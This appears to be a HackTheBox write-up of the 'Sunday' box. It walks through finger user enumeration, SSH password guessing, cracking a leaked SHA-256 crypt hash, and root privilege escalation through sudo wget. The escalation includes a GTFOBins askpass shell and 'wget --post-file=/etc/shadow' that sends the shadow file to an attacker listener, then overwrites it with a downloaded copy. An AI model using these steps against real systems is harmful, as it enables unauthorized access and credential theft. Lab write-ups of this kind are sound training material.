# Sunday - Easy Box

## Nmap Scan Results

```
$ sudo nmap -p- -sVC -oA nmap/sunday -vvv -T4 10.129.107.252
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-23 13:13 EST
NSE: Loaded 157 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:13
Completed NSE at 13:13, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:13
Completed NSE at 13:13, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:13
Completed NSE at 13:13, 0.00s elapsed
Initiating Ping Scan at 13:13
Scanning 10.129.107.252 [4 ports]
Completed Ping Scan at 13:13, 0.03s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 13:13
Completed Parallel DNS resolution of 1 host. at 13:13, 0.01s elapsed
DNS resolution of 1 IPs took 0.01s. Mode: Async [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 13:13
Scanning 10.129.107.252 [65535 ports]
Discovered open port 111/tcp on 10.129.107.252
Increasing send delay for 10.129.107.252 from 0 to 5 due to 27 out of 66 dropped probes since last increase.
Increasing send delay for 10.129.107.252 from 5 to 10 due to 11 out of 24 dropped probes since last increase.
SYN Stealth Scan Timing: About 1.86% done; ETC: 13:41 (0:27:17 remaining)
Warning: 10.129.107.252 giving up on port because retransmission cap hit (6).
SYN Stealth Scan Timing: About 3.93% done; ETC: 13:39 (0:24:50 remaining)
SYN Stealth Scan Timing: About 6.06% done; ETC: 13:38 (0:23:31 remaining)
SYN Stealth Scan Timing: About 9.06% done; ETC: 13:37 (0:22:15 remaining)
SYN Stealth Scan Timing: About 13.46% done; ETC: 13:37 (0:21:00 remaining)
SYN Stealth Scan Timing: About 18.25% done; ETC: 13:37 (0:19:47 remaining)
SYN Stealth Scan Timing: About 23.85% done; ETC: 13:37 (0:18:34 remaining)
SYN Stealth Scan Timing: About 29.13% done; ETC: 13:37 (0:17:19 remaining)
SYN Stealth Scan Timing: About 34.64% done; ETC: 13:37 (0:16:04 remaining)
Discovered open port 22022/tcp on 10.129.107.252
Discovered open port 515/tcp on 10.129.107.252
SYN Stealth Scan Timing: About 39.96% done; ETC: 13:38 (0:14:50 remaining)
SYN Stealth Scan Timing: About 45.19% done; ETC: 13:38 (0:13:33 remaining)
SYN Stealth Scan Timing: About 50.39% done; ETC: 13:38 (0:12:16 remaining)
SYN Stealth Scan Timing: About 55.42% done; ETC: 13:38 (0:11:00 remaining)
SYN Stealth Scan Timing: About 60.45% done; ETC: 13:37 (0:09:44 remaining)
Discovered open port 79/tcp on 10.129.107.252
SYN Stealth Scan Timing: About 65.36% done; ETC: 13:37 (0:08:29 remaining)
SYN Stealth Scan Timing: About 70.43% done; ETC: 13:37 (0:07:14 remaining)
SYN Stealth Scan Timing: About 75.38% done; ETC: 13:37 (0:06:00 remaining)
SYN Stealth Scan Timing: About 80.54% done; ETC: 13:37 (0:04:44 remaining)
Discovered open port 6787/tcp on 10.129.107.252
SYN Stealth Scan Timing: About 85.50% done; ETC: 13:37 (0:03:31 remaining)
SYN Stealth Scan Timing: About 90.67% done; ETC: 13:37 (0:02:15 remaining)
SYN Stealth Scan Timing: About 95.81% done; ETC: 13:37 (0:01:01 remaining)
Completed SYN Stealth Scan at 13:41, 1701.19s elapsed (65535 total ports)
Initiating Service scan at 13:41
Scanning 5 services on 10.129.107.252
Completed Service scan at 13:43, 89.34s elapsed (5 services on 1 host)
NSE: Script scanning 10.129.107.252.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:43
Completed NSE at 13:43, 10.43s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:43
Completed NSE at 13:43, 1.09s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:43
Completed NSE at 13:43, 0.00s elapsed
Nmap scan report for 10.129.107.252
Host is up, received echo-reply ttl 254 (0.039s latency).
Scanned at 2026-11-23 13:13:20 EST for 1803s
Not shown: 65375 closed tcp ports (reset), 155 filtered tcp ports (no-response)
PORT      STATE SERVICE REASON         VERSION
79/tcp    open  finger? syn-ack ttl 59
|_finger: No one logged on\x0D
| fingerprint-strings:
|   GenericLines:
|     No one logged on
|   GetRequest:
|     Login Name TTY Idle When Where
|     HTTP/1.0 ???
|   HTTPOptions:
|     Login Name TTY Idle When Where
|     HTTP/1.0 ???
|     OPTIONS ???
|   Help:
|     Login Name TTY Idle When Where
|     HELP ???
|   RTSPRequest:
|     Login Name TTY Idle When Where
|     OPTIONS ???
|     RTSP/1.0 ???
|   SSLSessionReq, TerminalServerCookie:
|_    Login Name TTY Idle When Where
111/tcp   open  rpcbind syn-ack ttl 63 2-4 (RPC #100000)
515/tcp   open  printer syn-ack ttl 59
6787/tcp  open  http    syn-ack ttl 59 Apache httpd
|_http-title: 400 Bad Request
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache
22022/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.4 (protocol 2.0)
| ssh-hostkey:
|   2048 aa:00:94:32:18:60:a4:93:3b:87:a4:b6:f8:02:68:0e (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDsG4q9TS6eAOrX6zI+R0CMMkCTfS36QDqQW5NcF/v9vmNWyL6xSZ8x38AB2T+Kbx672RqYCtKmHcZMFs55Q3hoWQE7YgWOJhXw9agE3aIjXiWCNhmmq4T5+zjbJWbF4OLkHzNzZ2qGHbhQD9Kbw9AmyW8ZS+P8AGC5fO36AVvgyS8+5YbA05N3UDKBbQu/WlpgyLfuNpAq9279mfq/MUWWRNKGKICF/jRB3lr2BMD+BhDjTooM7ySxpq7K9dfOgdmgqFrjdE4bkxBrPsWLF41YQy3hV0L/MJQE2h+s7kONmmZJMl4lAZ8PNUqQe6sdkDhL1Ex2+yQlvbyqQZw3xhuJ
|   256 da:2a:6c:fa:6b:b1:ea:16:1d:a6:54:a1:0b:2b:ee:48 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAII/0DH8qZiCfAzZNkSaAmT39TyBUFFwjdk8vm7ze+Wwm
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port79-TCP:V=7.95%I=7%D=11/23%Time=6B0488EC%P=x86_64-pc-linux-gnu%r(Gen
SF:ericLines,12,"No\x20one\x20logged\x20on\r\n")%r(GetRequest,93,"Login\x2
SF:0\x20\x20\x20\x20\x20\x20Name\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20TTY\x20\x20\x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x
SF:20\x20When\x20\x20\x20\x20Where\r\n/\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\nGET\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?
SF:\?\r\nHTTP/1\.0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20
SF:\?\?\?\r\n")%r(Help,5D,"Login\x20\x20\x20\x20\x20\x20\x20Name\x20\x20\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20TTY\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x20\x20\x20Where\r\nHELP
SF:\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\?\?\?\r\n")%r(HTTPOptions,93,"Login\x20\x20\x20\x20\x20\x20\x20Name\x
SF:20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20TTY\x20\x20\x
SF:20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x20\x20\x20Where
SF:\r\n/\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20\?\?\?\r\nHTTP/1\.0\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20\x20\x20\?\?\?\r\nOPTIONS\x20\x20\x20\x20\x20\x20\x20\x20
SF:\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\n")%r(RTSPRequest,93,"Login\x20\x2
SF:0\x20\x20\x20\x20\x20Name\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\x20\x20TTY\x20\x20\x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x20\x
SF:20When\x20\x20\x20\x20Where\r\n/\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\nOPTIONS\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\nRTSP/1\.0\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\n")%r(S
SF:SLSessionReq,5D,"Login\x20\x20\x20\x20\x20\x20\x20Name\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20TTY\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20Idle\x20\x20\x20\x20When\x20\x20\x20\x20Where\r\n\x16\x03\x2
SF:0\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x
SF:20\x20\?\?\?\r\n")%r(TerminalServerCookie,5D,"Login\x20\x20\x20\x20\x20
SF:\x20\x20Name\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x2
SF:0TTY\x20\x20\x20\x20\x20\x20\x20\x20\x20Idle\x20\x20\x20\x20When\x20\x2
SF:0\x20\x20Where\r\n\x03\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\
SF:x20\x20\x20\x20\x20\x20\x20\x20\x20\?\?\?\r\n");

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 13:43
Completed NSE at 13:43, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 13:43
Completed NSE at 13:43, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 13:43
Completed NSE at 13:43, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1802.60 seconds
           Raw packets sent: 150430 (6.619MB) | Rcvd: 66793 (2.672MB)
```

Surprisingly, this box had a lot of non-default ports open with really uncommon services, or so do I think cause I haven't really seen the services open on this box being open on any other boxes on `HackTheBox`. However, seeing a lot of not so common services on the box isn't really going to make me change my approach to it. So, I'll begin enumeration just like I almost always do, i.e., Sequentially.

One detail to note here is that the nmap script enumerated `TCP port 79` a little, & came out empty. So, I decided to start there.

## Enumerating TCP Port 79

I first went ahead & tried to see what kind of service is `finger`, & came to know that the service is utilized for retrieving details about computer users. Typicaly, the **user's login name**, **full name** & additional details (in some cases).

![](images/image.png)

A useful tool which can be used to enumerate users using the `finger` service is `finger-user-enum`, which can be cloned from [PentestMonkey's GitHub](https://github.com/pentestmonkey/finger-user-enum/).

```
$ git clone https://github.com/pentestmonkey/finger-user-enum.git
Cloning into 'finger-user-enum'...
remote: Enumerating objects: 11, done.
remote: Total 11 (delta 0), reused 0 (delta 0), pack-reused 11 (from 1)
Receiving objects: 100% (11/11), 80.73 KiB | 5.04 MiB/s, done.
Resolving deltas: 100% (1/1), done.
$ cd finger-user-enum/
$ ./finger-user-enum.pl -U /usr/share/seclists/Usernames/Names/names.txt -t 10.129.110.204
Starting finger-user-enum v1.0 ( http://pentestmonkey.net/tools/finger-user-enum )

 ----------------------------------------------------------
|                   Scan Information                       |
 ----------------------------------------------------------

Worker Processes ......... 5
Usernames file ........... /usr/share/seclists/Usernames/Names/names.txt
Target count ............. 1
Username count ........... 10735
Target TCP port .......... 79
Query timeout ............ 5 secs
Relay Server ............. Not used

[...snip...]
sammy@10.129.110.204: sammy           ???            ssh          <Nov 30 01:33> 10.10.17.235        ..
sunny@10.129.110.204: sunny           ???            ssh          <Nov 30 01:26> 10.10.17.235        ..
[...snip...]

10735 queries in 220 seconds (48.8 queries / sec)
```

The tool returned 16 results out of which only 2 seemed valid cause the rest looked like they contain some gibberish. However, we have 2 usernames to work with, so I added them to `users.txt` file.

```
$ cat users.txt
sammy
sunny
```

However, the name of the box is `Sunday` & there is a user on the box named `sunny`. So, I tried the password as `sunday` for the `sunny` user to `SSH` into the box & fortunately, it worked.

```
$ ssh sunny@10.129.110.204 -p 22022
(sunny@10.129.110.204) Password: 
Last login: Mon Nov 30 20:06:10 2026 from 10.10.17.235
Oracle Solaris 11.4.42.111.0                  Assembled December 2021
sunny@sunday:~$ pwd
/home/sunny
sunny@sunday:~$ ls
local.cshrc    local.login    local.profile
sunny@sunday:~$ file local.login 
local.login:    English text
sunny@sunday:~$ file local.profile 
local.profile:  English text
sunny@sunday:~$ cat local.login
#
# Copyright (c) 1991, 2018, Oracle and/or its affiliates. All rights reserved.
#
stty -istrip 
sunny@sunday:~$ cat local.profile 
#
# Copyright (c) 1991, 2018, Oracle and/or its affiliates. All rights reserved.
#
PATH=/usr/bin:/usr/sbin
export PATH
sunny@sunday:~$
```

## Post Exploitation

I wasn't able to find anything in the `/home/sunny/` directory, so I moved on & decided to start from the very root directory of the system, i.e., `/` directory.

```
sunny@sunday:~$ cd /
sunny@sunday:/$ ls
backup    boot      dev       etc       home      lib       mnt       nfs4      platform  root      sbin      tmp       var
bin       cdrom     devices   export    kernel    media     net       opt       proc      rpool     system    usr       zvboot
sunny@sunday:/$
```

There was a non-default directory inside the `/` directory, `/backup/` directory. So, I decided to take a look into that.

```
sunny@sunday:/$ cd backup/
sunny@sunday:/backup$ ls
agent22.backup  shadow.backup
sunny@sunday:/backup$ file agent22.backup
agent22.backup: ascii text
sunny@sunday:/backup$ file shadow.backup
shadow.backup:  ascii text
sunny@sunday:/backup$ cat shadow.backup
mysql:NP:::::::
openldap:*LK*:::::::
webservd:*LK*:::::::
postgres:NP:::::::
svctag:*LK*:6445::::::
nobody:*LK*:6445::::::
noaccess:*LK*:6445::::::
nobody4:*LK*:6445::::::
sammy:$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB:6445::::::
sunny:$5$iRMbpnBv$Zh7s6D7ColnogCdiVE5Flz9vCZOMkUFxklRhhaShxv3:17636::::::
```

And, I was able to retrieve the password hash for the user `sammy` in the `shadow.backup` file. I saved it to `hashes.txt` on my virtual machine & proceeded with cracking the hash.

```
$ cat hash.txt
$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB
$ hashid hash.txt
--File 'hash.txt'--
Analyzing '$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB'
[+] SHA-256 Crypt 
--End of file 'hash.txt'--
$ hashcat -hh | grep -i sha256crypt
   7400 | sha256crypt $5$, SHA256 (Unix)                             | Operating System
   7401 | MySQL $A$ (sha256crypt)                                    | Database Server
$ hashcat -m 7400 hash.txt /usr/share/wordlists/rockyou.txt
hashcat (v6.2.6) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #1: cpu-haswell-Intel(R) Core(TM) i7-14650HX, 4906/9876 MB (2048 MB allocatable), 16MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory required for this attack: 4 MB

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

Cracking performance lower than expected?

* Append -O to the commandline.
  This lowers the maximum supported password/salt length (usually down to 32).

* Append -w 3 to the commandline.
  This can cause your screen to lag.

* Append -S to the commandline.
  This has a drastic speed impact but can be better for specific attacks.
  Typical scenarios are a small wordlist but a large ruleset.

* Update your backend API runtime / driver the right way:
  https://hashcat.net/faq/wrongdriver

* Create more work items to make use of your parallelization power:
  https://hashcat.net/faq/morework

[s]tatus [p]ause [b]ypass [c]heckpoint [f]inish [q]uit => s

Session..........: hashcat
Status...........: Running
Hash.Mode........: 7400 (sha256crypt $5$, SHA256 (Unix))
Hash.Target......: $5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB
Time.Started.....: Mon Nov 30 15:17:43 2026 (21 secs)
Time.Estimated...: Mon Nov 30 15:45:48 2026 (27 mins, 44 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     8513 H/s (11.95ms) @ Accel:128 Loops:256 Thr:1 Vec:8
Recovered........: 0/1 (0.00%) Digests (total), 0/1 (0.00%) Digests (new)
Progress.........: 178176/14344385 (1.24%)
Rejected.........: 0/178176 (0.00%)
Restore.Point....: 178176/14344385 (1.24%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:3328-3584
Candidate.Engine.: Device Generator
Candidates.#1....: zdravko -> sandy09
Hardware.Mon.#1..: Util: 82%

$5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB:cooldude!

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 7400 (sha256crypt $5$, SHA256 (Unix))
Hash.Target......: $5$Ebkn8jlK$i6SSPa0.u7Gd.0oJOT4T421N2OvsfXqAT1vCoYUOigB
Time.Started.....: Mon Nov 30 15:17:43 2026 (24 secs)
Time.Estimated...: Mon Nov 30 15:18:07 2026 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:     8442 H/s (12.11ms) @ Accel:128 Loops:256 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 204800/14344385 (1.43%)
Rejected.........: 0/204800 (0.00%)
Restore.Point....: 202752/14344385 (1.41%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:4864-5000
Candidate.Engine.: Device Generator
Candidates.#1....: dompet -> bluepen
Hardware.Mon.#1..: Util: 78%

Started: Mon Nov 30 15:17:40 2026
Stopped: Mon Nov 30 15:18:08 2026
```

And hashcat was successfully able to crack the password from the hash itself, which came out to be `cooldude!`. So, I went ahead to SSH into the machine as the `sammy` user.

```
$ ssh sammy@10.129.110.204 -p 22022
(sammy@10.129.110.204) Password: 
Last login: Mon Nov 30 01:33:11 2026 from 10.10.17.235
Oracle Solaris 11.4.42.111.0                  Assembled December 2021
id
-bash-5.1$ id
uid=100(sammy) gid=10(staff)
-bash-5.1$ pwd
/home/sammy
-bash-5.1$ ls
user.txt
-bash-5.1$ wc -c user.txt 
33 user.txt
-bash-5.1$
```

And I was successfully able to retrieve the user flag, which was located at `/home/sammy/user.txt`.

## Privilege Escalation

As usual, the very first thing I do after retrieving the user flag is to check the sudo privileges of the current user.

```
bash-5.1$ sudo -l
User sammy may run the following commands on sunday:
    (root) NOPASSWD: /usr/bin/wget
```

And turns out, the user `sammy` can run `/usr/bin/wget` as sudo. There are numerous ways to get a shell through `wget`, but I'll do 2 approaches.

### Approach 1: GTFOBin

If we go on [GTFOBins](https://gtfobins.org/gtfobins/wget/), we can just copy paste the commands in order to get a shell as root.

![](images/image-1.png)

```
-bash-5.1$ echo -e '#!/bin/sh\n/bin/sh 1>&0' > /tmp/privesc.sh
-bash-5.1$ chmod +x /tmp/privesc.sh
-bash-5.1$ sudo /usr/bin/wget --use-askpass=/tmp/privesc.sh 0
root@sunday:/home/sammy# id
uid=0(root) gid=0(root)
root@sunday:/home/sammy# wc -c /root/root.txt                                                                                           
33 /root/root.txt
```

And we were successfully able to retrieve the root flag as well, which was located at `/root/root.txt`.

### Approach 2: Changing the contents of /etc/shadow

If we try to read the contents of the file `/etc/shadow` as the `sammy` user, it will fail cause by default, root privileges are required to even read the contents of the `/etc/shadow` file as it contains passwords of the users.

```
-bash-5.1$ cat /etc/shadow
cat: cannot open /etc/shadow: Permission denied
-bash-5.1$ ls -la /etc/shadow
-r--------   1 root     root         768 Dec  7  2023 /etc/shadow
```

However, we can use wget to `POST` data of a file to & from the host. What I'm trying to say is that we can use `--post-file=FILE` to send the contents of a `FILE` to an external host. To see it in action, I started a netcat listener on my virtual machine & made the wget request from the host.

```
$ nc -lvnp 8000
Listening on 0.0.0.0 8000
```

```
-bash-5.1$ sudo wget --post-file=/etc/shadow 10.10.17.235:8000/upload
--2026-11-30 20:44:25--  http://10.10.17.235:8000/upload
Connecting to 10.10.17.235:8000... connected.
HTTP request sent, awaiting response...
```

```
$ nc -lvnp 8000
Listening on 0.0.0.0 8000
Connection received on 10.129.111.50 58497
POST /upload HTTP/1.1
User-Agent: Wget/1.20.3 (solaris2.11)
Accept: */*
Accept-Encoding: identity
Host: 10.10.17.235:8000
Connection: Keep-Alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 768

root:$5$rounds=10000$fIoXFZ5A$k7PlwsiH0wAyVOcKaAYl/Mo1Iq6XYfJlFXs58aA4Sr3:18969::::::263424
daemon:NP:6445::::::
bin:NP:6445::::::
sys:NP:6445::::::
adm:NP:6445::::::
dladm:*LK*:17760::::::
netadm:*LK*:17760::::::
netcfg:*LK*:17760::::::
dhcpserv:*LK*:17760::::::
ftp:*LK*:17760::::::
sshd:*LK*:17760::::::
smmsp:NP:17760::::::
aiuser:*LK*:17760::::::
ikeuser:*LK*:17760::::::
lp:NP:6445::::::
openldap:NP:17760::::::
webservd:*LK*:17760::::::
unknown:*LK*:17760::::::
pkg5srv:NP:17760::::::
nobody:*LK*:17760::::::
noaccess:*LK*:6445::::::
nobody4:*LK*:6445::::::
sammy:$5$rounds=10000$lUpW4prM$aKFJxjI7vlcj5DDvwIgYGy707a84mIEi0ZQK3XIDqT2:18980::::::
sunny:$5$rounds=10000$bioFdRBN$1TTdfQFfhjNicxWhH07f8BIHABZ8di01CXWYTT5rMn9:18980::::::2661408
_ntp:*LK*:19698::::::
```

And as we can see, we have the `/etc/shadow` file which is present on the host. Now, we can change the password of the `root` user & replace the original `/etc/shadow` file with this file. Doing so would change the password of the `root` user & we can just simply use `su -` to change the user from `sammy` to `root`. I decided to change the password of the `root` user to `cooldude!`, since I already have the hash of the password.

```
$ cat shadow 
root:$5$rounds=10000$lUpW4prM$aKFJxjI7vlcj5DDvwIgYGy707a84mIEi0ZQK3XIDqT2:18969::::::263424
daemon:NP:6445::::::
bin:NP:6445::::::
sys:NP:6445::::::
adm:NP:6445::::::
dladm:*LK*:17760::::::
netadm:*LK*:17760::::::
netcfg:*LK*:17760::::::
dhcpserv:*LK*:17760::::::
ftp:*LK*:17760::::::
sshd:*LK*:17760::::::
smmsp:NP:17760::::::
aiuser:*LK*:17760::::::
ikeuser:*LK*:17760::::::
lp:NP:6445::::::
openldap:NP:17760::::::
webservd:*LK*:17760::::::
unknown:*LK*:17760::::::
pkg5srv:NP:17760::::::
nobody:*LK*:17760::::::
noaccess:*LK*:6445::::::
nobody4:*LK*:6445::::::
sammy:$5$rounds=10000$lUpW4prM$aKFJxjI7vlcj5DDvwIgYGy707a84mIEi0ZQK3XIDqT2:18980::::::
sunny:$5$rounds=10000$bioFdRBN$1TTdfQFfhjNicxWhH07f8BIHABZ8di01CXWYTT5rMn9:18980::::::2661408
_ntp:*LK*:19698::::::
$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.111.50 - - [30/Nov/2026 15:49:57] "GET /shadow HTTP/1.1" 200 -
```

```
-bash-5.1$ sudo wget http://10.10.17.235:8000/shadow -O /etc/shadow
--2026-11-30 20:50:04--  http://10.10.17.235:8000/shadow
Connecting to 10.10.17.235:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 768 [application/octet-stream]
Saving to: ‘/etc/shadow’

/etc/shadow                       100%[=============================================================>]     768  --.-KB/s    in 0s      

2026-11-30 20:50:04 (83.1 MB/s) - ‘/etc/shadow’ saved [768/768]
```

Now that we have changed the file's contents, we should now be able to use `su -` followed by the password `cooldude!` when prompted to switch the user from `sammy` to `root`.

```
-bash-5.1$ su -
Password: 
Oracle Solaris 11.4.42.111.0                  Assembled December 2021
You have new mail.
root@sunday:~# id
uid=0(root) gid=0(root)
root@sunday:~# wc -c /root/root.txt
33 /root/root.txt
```